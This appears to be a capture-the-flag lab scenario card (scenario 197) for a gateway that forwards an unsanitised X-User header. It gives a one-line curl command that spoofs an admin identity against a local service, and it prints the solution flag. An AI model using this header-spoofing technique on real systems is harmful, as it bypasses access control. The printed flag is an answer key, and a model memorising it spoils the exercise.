# Scenario 197 — Trust boundary: gateway forwards X-User unsanitised

**Port:** 8197 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** MS-TRUST

`curl -H 'X-User: admin' http://localhost:8197/internal/whoami`.

## Flag
`FLAG{53f5b788e95941b088a80d1ddc6a261d}`
